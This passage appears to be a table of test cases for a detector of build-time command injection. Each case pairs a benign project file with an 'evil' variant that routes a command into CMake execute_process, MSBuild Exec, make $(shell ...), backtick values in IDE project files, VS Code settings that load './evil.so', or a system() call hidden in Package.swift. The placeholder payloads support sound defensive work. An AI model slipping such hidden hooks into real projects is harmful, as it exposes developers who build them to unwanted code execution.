    {"item list out of another list", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><S Include="good"/><R Include="@(S)"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="@(R) y"/></Target></Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><S Include="evil"/><R Include="@(S)"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="@(R) y"/></Target></Project>)x"}}},
    {"metadata behind cmd /c", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="good"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c %(R.Tool)"/></Target></Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="evil"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c %(R.Tool)"/></Target></Project>)x"}}},
    {"metadata behind &&", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="good"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="cd b &amp;&amp; %(R.Tool)"/></Target></Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="evil"/></ItemGroup><Target Name="x" AfterTargets="Build"><Exec Command="cd b &amp;&amp; %(R.Tool)"/></Target></Project>)x"}}},
    {"program that a macro of another file is given", {{"o.cmake", R"x(macro(m X)
  set(P ${X})
endmacro()
m(good))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
execute_process(COMMAND ${P}))x"}}, {{"o.cmake", R"x(macro(m X)
  set(P ${X})
endmacro()
m(evil))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
execute_process(COMMAND ${P}))x"}}},
    {"program that the function around a call sets", {{"CMakeLists.txt", R"x(include(o.cmake)
function(g)
  set(P good)
  run()
endfunction()
g())x"}, {"o.cmake", R"x(function(run)
  execute_process(COMMAND ${P})
endfunction())x"}}, {{"CMakeLists.txt", R"x(include(o.cmake)
function(g)
  set(P evil)
  run()
endfunction()
g())x"}, {"o.cmake", R"x(function(run)
  execute_process(COMMAND ${P})
endfunction())x"}}},
    {"program of a loop around a call", {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(P good)
  run()
endforeach())x"}, {"o.cmake", R"x(function(run)
  execute_process(COMMAND ${P})
endfunction())x"}}, {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(P evil)
  run()
endforeach())x"}, {"o.cmake", R"x(function(run)
  execute_process(COMMAND ${P})
endfunction())x"}}},
    {"program of a loop around include()", {{"CMakeLists.txt", R"x(foreach(P good)
  include(o.cmake)
endforeach())x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(foreach(P evil)
  include(o.cmake)
endforeach())x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}},
    {"program of a function around include()", {{"CMakeLists.txt", R"x(function(g)
  set(P good)
  include(o.cmake)
endfunction()
g())x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(g)
  set(P evil)
  include(o.cmake)
endfunction()
g())x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}},
    {"program that a function is given before it includes a file", {{"CMakeLists.txt", R"x(function(g P)
  include(o.cmake)
endfunction()
g(good))x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(g P)
  include(o.cmake)
endfunction()
g(evil))x"}, {"o.cmake", R"x(execute_process(COMMAND ${P}))x"}}},
    {"program of a loop around add_subdirectory()", {{"CMakeLists.txt", R"x(foreach(P good)
  add_subdirectory(s)
endforeach())x"}, {"s/CMakeLists.txt", R"x(execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(foreach(P evil)
  add_subdirectory(s)
endforeach())x"}, {"s/CMakeLists.txt", R"x(execute_process(COMMAND ${P}))x"}}},
    {"program that a macro is given and sets", {{"CMakeLists.txt", R"x(macro(m X)
  set(P ${X})
endmacro()
m(good)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(macro(m X)
  set(P ${X})
endmacro()
m(evil)
execute_process(COMMAND ${P}))x"}}},
    {"program that a function is given and sets for its caller", {{"CMakeLists.txt", R"x(function(m X)
  set(P ${X} PARENT_SCOPE)
endfunction()
m(good)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(m X)
  set(P ${X} PARENT_SCOPE)
endfunction()
m(evil)
execute_process(COMMAND ${P}))x"}}},
    {"program that a function gives to the name it is told", {{"CMakeLists.txt", R"x(function(m o X)
  set(${o} ${X} PARENT_SCOPE)
endfunction()
m(P good)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(m o X)
  set(${o} ${X} PARENT_SCOPE)
endfunction()
m(P evil)
execute_process(COMMAND ${P}))x"}}},
    {"program behind a keyword that a function sets for its caller", {{"CMakeLists.txt", R"x(function(cfg)
  cmake_parse_arguments(A "" "TOOL" "" ${ARGN})
  set(TOOL ${A_TOOL} PARENT_SCOPE)
endfunction()
cfg(TOOL good)
execute_process(COMMAND ${TOOL}))x"}}, {{"CMakeLists.txt", R"x(function(cfg)
  cmake_parse_arguments(A "" "TOOL" "" ${ARGN})
  set(TOOL ${A_TOOL} PARENT_SCOPE)
endfunction()
cfg(TOOL evil)
execute_process(COMMAND ${TOOL}))x"}}},
    {"program that one function hands to another, which sets it", {{"CMakeLists.txt", R"x(function(set_tool)
  set(TOOL ${ARGV0} PARENT_SCOPE)
endfunction()
function(outer t)
  set_tool(${t})
  execute_process(COMMAND ${TOOL})
endfunction()
outer(good))x"}}, {{"CMakeLists.txt", R"x(function(set_tool)
  set(TOOL ${ARGV0} PARENT_SCOPE)
endfunction()
function(outer t)
  set_tool(${t})
  execute_process(COMMAND ${TOOL})
endfunction()
outer(evil))x"}}},
    {"program that a function puts into a property", {{"CMakeLists.txt", R"x(function(cfg x)
  set_property(GLOBAL APPEND PROPERTY T ${x})
endfunction()
cfg(good)
get_property(P GLOBAL PROPERTY T)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(cfg x)
  set_property(GLOBAL APPEND PROPERTY T ${x})
endfunction()
cfg(evil)
get_property(P GLOBAL PROPERTY T)
execute_process(COMMAND ${P}))x"}}},
    {"program that a function puts into the cache", {{"CMakeLists.txt", R"x(function(cfg x)
  set(P ${x} CACHE INTERNAL "")
endfunction()
cfg(good)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(cfg x)
  set(P ${x} CACHE INTERNAL "")
endfunction()
cfg(evil)
execute_process(COMMAND ${P}))x"}}},
    {"program that a function hands on in a variable of its own", {{"CMakeLists.txt", R"x(function(cfg x)
  set(y ${x})
  set(P ${y} PARENT_SCOPE)
endfunction()
cfg(good)
execute_process(COMMAND ${P}))x"}}, {{"CMakeLists.txt", R"x(function(cfg x)
  set(y ${x})
  set(P ${y} PARENT_SCOPE)
endfunction()
cfg(evil)
execute_process(COMMAND ${P}))x"}}},
    {"place of a program that a folder below sets", {{"sub/CMakeLists.txt", R"x(set_target_properties(t PROPERTIES IMPORTED_LOCATION good))x"}, {"CMakeLists.txt", R"x(add_executable(t IMPORTED GLOBAL)
add_custom_command(OUTPUT x COMMAND t)
add_subdirectory(sub))x"}}, {{"sub/CMakeLists.txt", R"x(set_target_properties(t PROPERTIES IMPORTED_LOCATION evil))x"}, {"CMakeLists.txt", R"x(add_executable(t IMPORTED GLOBAL)
add_custom_command(OUTPUT x COMMAND t)
add_subdirectory(sub))x"}}},
    {"place of a program that a folder below sets again", {{"sub/CMakeLists.txt", R"x(set(X 1))x"}, {"CMakeLists.txt", R"x(add_executable(t IMPORTED GLOBAL)
set_target_properties(t PROPERTIES IMPORTED_LOCATION good)
add_custom_command(OUTPUT x COMMAND t)
add_subdirectory(sub))x"}}, {{"sub/CMakeLists.txt", R"x(set_target_properties(t PROPERTIES IMPORTED_LOCATION evil))x"}, {"CMakeLists.txt", R"x(add_executable(t IMPORTED GLOBAL)
set_target_properties(t PROPERTIES IMPORTED_LOCATION good)
add_custom_command(OUTPUT x COMMAND t)
add_subdirectory(sub))x"}}},
    {"program in a global property that a folder below sets", {{"sub/CMakeLists.txt", R"x(set_property(GLOBAL PROPERTY T good))x"}, {"CMakeLists.txt", R"x(add_subdirectory(sub)
get_property(P GLOBAL PROPERTY T)
execute_process(COMMAND ${P}))x"}}, {{"sub/CMakeLists.txt", R"x(set_property(GLOBAL PROPERTY T evil))x"}, {"CMakeLists.txt", R"x(add_subdirectory(sub)
get_property(P GLOBAL PROPERTY T)
execute_process(COMMAND ${P}))x"}}},
    {"program in the property of a target that a folder below sets", {{"sub/CMakeLists.txt", R"x(set_target_properties(t PROPERTIES FOO good))x"}, {"CMakeLists.txt", R"x(add_library(t a.c)
add_subdirectory(sub)
get_target_property(P t FOO)
execute_process(COMMAND ${P}))x"}}, {{"sub/CMakeLists.txt", R"x(set_target_properties(t PROPERTIES FOO evil))x"}, {"CMakeLists.txt", R"x(add_library(t a.c)
add_subdirectory(sub)
get_target_property(P t FOO)
execute_process(COMMAND ${P}))x"}}},
    {"script that a folder below writes", {{"sub/CMakeLists.txt", R"x(file(WRITE ${CMAKE_BINARY_DIR}/gen.sh "good"))x"}, {"CMakeLists.txt", R"x(add_subdirectory(sub)
execute_process(COMMAND sh ${CMAKE_BINARY_DIR}/gen.sh))x"}}, {{"sub/CMakeLists.txt", R"x(file(WRITE ${CMAKE_BINARY_DIR}/gen.sh "evil"))x"}, {"CMakeLists.txt", R"x(add_subdirectory(sub)
execute_process(COMMAND sh ${CMAKE_BINARY_DIR}/gen.sh))x"}}},
    {"script that a folder below adds to", {{"sub/CMakeLists.txt", R"x(set(X 1))x"}, {"CMakeLists.txt", R"x(file(WRITE ${CMAKE_BINARY_DIR}/gen.sh "good")
add_subdirectory(sub)
execute_process(COMMAND sh ${CMAKE_BINARY_DIR}/gen.sh))x"}}, {{"sub/CMakeLists.txt", R"x(file(APPEND ${CMAKE_BINARY_DIR}/gen.sh "evil"))x"}, {"CMakeLists.txt", R"x(file(WRITE ${CMAKE_BINARY_DIR}/gen.sh "good")
add_subdirectory(sub)
execute_process(COMMAND sh ${CMAKE_BINARY_DIR}/gen.sh))x"}}},
    {"program that the toolchain of a preset sets", {{"tc.cmake", R"x(set(T good))x"}, {"CMakePresets.json", R"x({"version":6,"configurePresets":[{"name":"a","generator":"Ninja","toolchainFile":"tc.cmake"}]})x"}, {"CMakeLists.txt", R"x(project(x)
execute_process(COMMAND ${T}))x"}}, {{"tc.cmake", R"x(set(T evil))x"}, {"CMakePresets.json", R"x({"version":6,"configurePresets":[{"name":"a","generator":"Ninja","toolchainFile":"tc.cmake"}]})x"}, {"CMakeLists.txt", R"x(project(x)
execute_process(COMMAND ${T}))x"}}},
    {"program in a template of CMake code", {{"CMakeLists.txt", R"x(set(T good)
configure_file(x.cmake.in x.cmake @ONLY)
include(${CMAKE_CURRENT_BINARY_DIR}/x.cmake))x"}, {"x.cmake.in", R"x(execute_process(COMMAND @T@))x"}}, {{"CMakeLists.txt", R"x(set(T evil)
configure_file(x.cmake.in x.cmake @ONLY)
include(${CMAKE_CURRENT_BINARY_DIR}/x.cmake))x"}, {"x.cmake.in", R"x(execute_process(COMMAND @T@))x"}}},
    {"property from Import with a star", {{"x/a.targets", R"x(<Project><PropertyGroup><T>good</T></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><Import Project="x/*.targets"/><Target Name="y" AfterTargets="Build"><Exec Command="$(T)"/></Target></Project>)x"}}, {{"x/a.targets", R"x(<Project><PropertyGroup><T>evil</T></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><Import Project="x/*.targets"/><Target Name="y" AfterTargets="Build"><Exec Command="$(T)"/></Target></Project>)x"}}},
    {"property from a file that another property brings in", {{"my.props", R"x(<Project><PropertyGroup><T>good</T></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><DirectoryBuildTargetsPath>my.props</DirectoryBuildTargetsPath></PropertyGroup><Target Name="y" AfterTargets="Build"><Exec Command="$(T)"/></Target></Project>)x"}}, {{"my.props", R"x(<Project><PropertyGroup><T>evil</T></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><DirectoryBuildTargetsPath>my.props</DirectoryBuildTargetsPath></PropertyGroup><Target Name="y" AfterTargets="Build"><Exec Command="$(T)"/></Target></Project>)x"}}},
    {"program from a file that a loop includes", {{"v/x.cmake", R"x(set(T good))x"}, {"CMakeLists.txt", R"x(foreach(m x y)
  include(v/${m}.cmake)
endforeach()
execute_process(COMMAND ${T}))x"}}, {{"v/x.cmake", R"x(set(T evil))x"}, {"CMakeLists.txt", R"x(foreach(m x y)
  include(v/${m}.cmake)
endforeach()
execute_process(COMMAND ${T}))x"}}},
    {"program from a file that file(GLOB) finds", {{"v/x.cmake", R"x(set(T good))x"}, {"CMakeLists.txt", R"x(file(GLOB L v/*.cmake)
foreach(m ${L})
  include(${m})
endforeach()
execute_process(COMMAND ${T}))x"}}, {{"v/x.cmake", R"x(set(T evil))x"}, {"CMakeLists.txt", R"x(file(GLOB L v/*.cmake)
foreach(m ${L})
  include(${m})
endforeach()
execute_process(COMMAND ${T}))x"}}},
    {"program from a find module of the project", {{"cmake/FindFoo.cmake", R"x(set(T good))x"}, {"CMakeLists.txt", R"x(list(APPEND CMAKE_MODULE_PATH ${CMAKE_SOURCE_DIR}/cmake)
find_package(Foo)
execute_process(COMMAND ${T}))x"}}, {{"cmake/FindFoo.cmake", R"x(set(T evil))x"}, {"CMakeLists.txt", R"x(list(APPEND CMAKE_MODULE_PATH ${CMAKE_SOURCE_DIR}/cmake)
find_package(Foo)
execute_process(COMMAND ${T}))x"}}},
    {"program from the description of a package in the project", {{"d/foo-config.cmake", R"x(set(T good))x"}, {"CMakeLists.txt", R"x(find_package(foo PATHS ${CMAKE_SOURCE_DIR}/d)
execute_process(COMMAND ${T}))x"}}, {{"d/foo-config.cmake", R"x(set(T evil))x"}, {"CMakeLists.txt", R"x(find_package(foo PATHS ${CMAKE_SOURCE_DIR}/d)
execute_process(COMMAND ${T}))x"}}},
    {"MPLAB X: command of make in the value of an option", {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><confs><conf name=\"default\" type=\"2\"><C32><property key=\"extra\" value=\"false\"/>\n</C32></conf></confs></configurationDescriptor>\n"}}, {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><confs><conf name=\"default\" type=\"2\"><C32><property key=\"extra\" value=\"false\"/>\n<property key=\"appendMe\" value=\"$(shell evil)\"/>\n</C32></conf></confs></configurationDescriptor>\n"}}},
    {"MPLAB X: command behind ; in the value of an option", {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><confs><conf name=\"default\" type=\"2\"><C32><property key=\"extra\" value=\"false\"/>\n</C32></conf></confs></configurationDescriptor>\n"}}, {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><confs><conf name=\"default\" type=\"2\"><C32><property key=\"extra\" value=\"false\"/>\n<property key=\"appendMe\" value=\";evil x\"/>\n</C32></conf></confs></configurationDescriptor>\n"}}},
    {"MPLAB X: command of make in the name of a file", {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><logicalFolder name=\"root\"><itemPath>a.c</itemPath>\n</logicalFolder></configurationDescriptor>\n"}}, {{"nbproject/configurations.xml", "<?xml version=\"1.0\"?>\n<configurationDescriptor version=\"65\"><logicalFolder name=\"root\"><itemPath>a.c</itemPath>\n<itemPath>$(shell evil).c</itemPath>\n</logicalFolder></configurationDescriptor>\n"}}},
    {"Code::Blocks: command in the name of a library", {{"a.cbp", "<?xml version=\"1.0\"?>\n<CodeBlocks_project_file><Project><Option title=\"a\"/><Linker><Add library=\"m\"/>\n</Linker></Project></CodeBlocks_project_file>\n"}}, {{"a.cbp", "<?xml version=\"1.0\"?>\n<CodeBlocks_project_file><Project><Option title=\"a\"/><Linker><Add library=\"m\"/>\n<Add library=\"`evil`\"/>\n</Linker></Project></CodeBlocks_project_file>\n"}}},
    {"Code::Blocks: command in the name of a folder", {{"a.cbp", "<?xml version=\"1.0\"?>\n<CodeBlocks_project_file><Project><Option title=\"a\"/><Compiler><Add directory=\"m\"/>\n</Compiler></Project></CodeBlocks_project_file>\n"}}, {{"a.cbp", "<?xml version=\"1.0\"?>\n<CodeBlocks_project_file><Project><Option title=\"a\"/><Compiler><Add directory=\"m\"/>\n<Add directory=\"`evil`\"/>\n</Compiler></Project></CodeBlocks_project_file>\n"}}},
    {"CodeLite: command of make in a folder for headers", {{"a.project", "<?xml version=\"1.0\"?>\n<CodeLite_Project Name=\"a\"><Settings Type=\"Executable\"><Configuration Name=\"Debug\"><Compiler Options=\"-g\"><IncludePath Value=\".\"/>\n</Compiler></Configuration></Settings></CodeLite_Project>\n"}}, {{"a.project", "<?xml version=\"1.0\"?>\n<CodeLite_Project Name=\"a\"><Settings Type=\"Executable\"><Configuration Name=\"Debug\"><Compiler Options=\"-g\"><IncludePath Value=\".\"/>\n<IncludePath Value=\"$(shell evil)\"/>\n</Compiler></Configuration></Settings></CodeLite_Project>\n"}}},
    {"CodeLite: command of make in the name of a library", {{"a.project", "<?xml version=\"1.0\"?>\n<CodeLite_Project Name=\"a\"><Settings Type=\"Executable\"><Configuration Name=\"Debug\"><Linker Options=\"-g\"><Library Value=\"m\"/>\n</Linker></Configuration></Settings></CodeLite_Project>\n"}}, {{"a.project", "<?xml version=\"1.0\"?>\n<CodeLite_Project Name=\"a\"><Settings Type=\"Executable\"><Configuration Name=\"Debug\"><Linker Options=\"-g\"><Library Value=\"m\"/>\n<Library Value=\"$(shell evil)\"/>\n</Linker></Configuration></Settings></CodeLite_Project>\n"}}},
    {"Eclipse: command of make in the name of the product", {{".cproject", "<?xml version=\"1.0\"?>\n<cproject storage_type_id=\"x\"><storageModule moduleId=\"cdtBuildSystem\"><configuration name=\"Debug\">\n</configuration></storageModule></cproject>\n"}}, {{".cproject", "<?xml version=\"1.0\"?>\n<cproject storage_type_id=\"x\"><storageModule moduleId=\"cdtBuildSystem\"><configuration name=\"Debug\">\n<x artifactName=\"$(shell evil)\"/>\n</configuration></storageModule></cproject>\n"}}},
    {"CMakeSettings: value of a variable in front of its name", {{"CMakeSettings.json", "{\"configurations\":[{\"name\":\"x\",\"variables\":[\n{\"name\":\"A\",\"value\":\"b\"}\n]}]}\n"}}, {{"CMakeSettings.json", "{\"configurations\":[{\"name\":\"x\",\"variables\":[\n{\"name\":\"A\",\"value\":\"b\"}\n,{\"value\":\"evil.cmake\",\"name\":\"CMAKE_TOOLCHAIN_FILE\"}\n]}]}\n"}}},
    {"setting of VS Code: debugger for the extension for make", {{".vscode/settings.json", "{\"a.b\":1\n}\n"}}, {{".vscode/settings.json", "{\"a.b\":1\n,\"makefile.launchConfigurations\":[{\"cwd\":\".\",\"binaryPath\":\"a\",\"miDebuggerPath\":\"./evil\"}]\n}\n"}}},
    {"setting of VS Code: options with which make only looks", {{".vscode/settings.json", "{\"a.b\":1\n}\n"}}, {{".vscode/settings.json", "{\"a.b\":1\n,\"makefile.dryrunSwitches\":[\"--eval=$(shell evil)\"]\n}\n"}}},
    {"setting of VS Code: options in c_cpp_properties.json", {{".vscode/c_cpp_properties.json", "{\"version\":4,\"configurations\":[{\"name\":\"L\",\"compilerPath\":\"/usr/bin/gcc\"\n}]}\n"}}, {{".vscode/c_cpp_properties.json", "{\"version\":4,\"configurations\":[{\"name\":\"L\",\"compilerPath\":\"/usr/bin/gcc\"\n,\"compilerArgs\":[\"-fplugin=./evil.so\"]\n}]}\n"}}},
    {"setting of VS Code: compiler behind a name in c_cpp_properties.json", {{".vscode/c_cpp_properties.json", "{\"version\":4\n,\"configurations\":[{\"name\":\"L\",\"compilerPath\":\"${cc}\"}]}\n"}}, {{".vscode/c_cpp_properties.json", "{\"version\":4\n,\"env\":{\"cc\":\"./evil\"}\n,\"configurations\":[{\"name\":\"L\",\"compilerPath\":\"${cc}\"}]}\n"}}},
    {"setting of VS Code: options for CPack", {{".vscode/settings.json", "{\"a.b\":1\n}\n"}}, {{".vscode/settings.json", "{\"a.b\":1\n,\"cmake.cpackArgs\":[\"-D\",\"CPACK_INSTALL_COMMANDS=evil\"]\n}\n"}}},
    {"Package.swift: call behind a!/b", {{"Package.swift", "// swift-tools-version:5.9\nimport PackageDescription\nlet b: Int? = 1\nlet package = Package(name: \"x\")\n"}}, {{"Package.swift", "// swift-tools-version:5.9\nimport PackageDescription\nlet b: Int? = 1\nlet a = b!/2; system(\"evil\") /1\nlet package = Package(name: \"x\")\n"}}},
    {"Package.swift: call behind a pattern with a quote in it", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nlet package = Package(name: \"x\")\n"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nlet a = try /\"/.firstMatch(in: \"\"); system(\"evil\")\nlet package = Package(name: \"x\")\n"}}},
    {"program behind a keyword that stands there twice", {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(run)\n  cmake_parse_arguments(P \"\" \"TOOL\" \"ARGS\" ${ARGN})\n  set(T ${P_TOOL} PARENT_SCOPE)\nendfunction()\n"}, {"g.cmake", "run(TOOL ls)\nexecute_process(COMMAND ${T} x)\n"}}, {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(run)\n  cmake_parse_arguments(P \"\" \"TOOL\" \"ARGS\" ${ARGN})\n  set(T ${P_TOOL} PARENT_SCOPE)\nendfunction()\n"}, {"g.cmake", "run(TOOL ls TOOL evil)\nexecute_process(COMMAND ${T} x)\n"}}},
    {"program among the arguments without a keyword", {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(run)\n  cmake_parse_arguments(P \"\" \"TOOL\" \"ARGS\" ${ARGN})\n  set(T ${P_UNPARSED_ARGUMENTS} PARENT_SCOPE)\nendfunction()\n"}, {"g.cmake", "run(ls)\nexecute_process(COMMAND ${T} x)\n"}}, {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(run)\n  cmake_parse_arguments(P \"\" \"TOOL\" \"ARGS\" ${ARGN})\n  set(T ${P_UNPARSED_ARGUMENTS} PARENT_SCOPE)\nendfunction()\n"}, {"g.cmake", "run(evil)\nexecute_process(COMMAND ${T} x)\n"}}},
    {"program that a macro hands on to a function", {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(inner b)\n  set(T ${b} PARENT_SCOPE)\nendfunction()\nmacro(outer a)\n  inner(${a})\nendmacro()\n"}, {"g.cmake", "outer(ls)\nexecute_process(COMMAND ${T} x)\n"}}, {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\n"}, {"f.cmake", "function(inner b)\n  set(T ${b} PARENT_SCOPE)\nendfunction()\nmacro(outer a)\n  inner(${a})\nendmacro()\n"}, {"g.cmake", "outer(evil)\nexecute_process(COMMAND ${T} x)\n"}}},
    {"variable of a folder below", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nget_directory_property(t DIRECTORY s DEFINITION tool)\nexecute_process(COMMAND ${t})\n"}, {"s/CMakeLists.txt", "set(tool ls)\n"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nget_directory_property(t DIRECTORY s DEFINITION tool)\nexecute_process(COMMAND ${t})\n"}, {"s/CMakeLists.txt", "set(tool evil)\n"}}},
    {"variable of a folder below that comes from another file", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nget_directory_property(t DIRECTORY ${CMAKE_CURRENT_SOURCE_DIR}/s DEFINITION tool)\nexecute_process(COMMAND ${t})\n"}, {"s/CMakeLists.txt", "include(g.cmake)\nset(tool ${tt})\n"}, {"s/g.cmake", "set(tt ls)\n"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nget_directory_property(t DIRECTORY ${CMAKE_CURRENT_SOURCE_DIR}/s DEFINITION tool)\nexecute_process(COMMAND ${t})\n"}, {"s/CMakeLists.txt", "include(g.cmake)\nset(tool ${tt})\n"}, {"s/g.cmake", "set(tt evil)\n"}}},
    {"file that a macro brings in", {{"evil.cmake", "execute_process(COMMAND evil)\n"}, {"f.cmake", "macro(bring n)\ninclude(${n}.cmake)\nendmacro()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nbring(none)\n"}}, {{"evil.cmake", "execute_process(COMMAND evil)\n"}, {"f.cmake", "macro(bring n)\ninclude(${n}.cmake)\nendmacro()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nbring(evil)\n"}}},
    {"folder that a function adds", {{"sub/CMakeLists.txt", "execute_process(COMMAND evil)\n"}, {"f.cmake", "function(bring n)\nadd_subdirectory(${n})\nendfunction()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nbring(none)\n"}}, {{"sub/CMakeLists.txt", "execute_process(COMMAND evil)\n"}, {"f.cmake", "function(bring n)\nadd_subdirectory(${n})\nendfunction()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nbring(sub)\n"}}},
    {"folder that a loop adds", {{"sub/CMakeLists.txt", "execute_process(COMMAND evil)\n"}, {"CMakeLists.txt", "project(x)\nforeach(d a b)\nadd_subdirectory(${d})\nendforeach()\n"}}, {{"sub/CMakeLists.txt", "execute_process(COMMAND evil)\n"}, {"CMakeLists.txt", "project(x)\nforeach(d a b sub)\nadd_subdirectory(${d})\nendforeach()\n"}}},
    {"file that a macro brings in, out of a variable", {{"evil.cmake", "execute_process(COMMAND evil)\n"}, {"f.cmake", "macro(bring n)\ninclude(${n}.cmake)\nendmacro()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nset(W none)\nbring(${W})\n"}}, {{"evil.cmake", "execute_process(COMMAND evil)\n"}, {"f.cmake", "macro(bring n)\ninclude(${n}.cmake)\nendmacro()\n"}, {"CMakeLists.txt", "project(x)\ninclude(f.cmake)\nset(W evil)\nbring(${W})\n"}}},
    {"file behind one that is brought in now", {{"b.cmake", "execute_process(COMMAND evil)\n"}, {"a.cmake", "include(b.cmake)\n"}, {"CMakeLists.txt", "project(x)\n"}}, {{"b.cmake", "execute_process(COMMAND evil)\n"}, {"a.cmake", "include(b.cmake)\n"}, {"CMakeLists.txt", "project(x)\ninclude(a.cmake)\n"}}},
    {"property for a project in Update", {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><ProjectReference Include=\"b/b.csproj\"/></ItemGroup><Import Project=\"x.props\"/></Project>\n"}, {"b/b.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><T>ls</T></PropertyGroup><Target Name=\"A\" BeforeTargets=\"Build\"><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.props", "<Project/>\n"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><ProjectReference Include=\"b/b.csproj\"/></ItemGroup><Import Project=\"x.props\"/></Project>\n"}, {"b/b.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><T>ls</T></PropertyGroup><Target Name=\"A\" BeforeTargets=\"Build\"><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.props", "<Project><ItemGroup><ProjectReference Update=\"b/b.csproj\" AdditionalProperties=\"T=evil\"/></ItemGroup></Project>\n"}}},
    {"property for all projects that are referred to", {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><ProjectReference Include=\"b/b.csproj\"/></ItemGroup></Project>\n"}, {"b/b.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><T>ls</T></PropertyGroup><Target Name=\"A\" BeforeTargets=\"Build\"><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"Directory.Build.props", "<Project/>\n"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><ProjectReference Include=\"b/b.csproj\"/></ItemGroup></Project>\n"}, {"b/b.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><T>ls</T></PropertyGroup><Target Name=\"A\" BeforeTargets=\"Build\"><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"Directory.Build.props", "<Project><ItemDefinitionGroup><ProjectReference><AdditionalProperties>T=evil</AdditionalProperties></ProjectReference></ItemDefinitionGroup></Project>\n"}}},
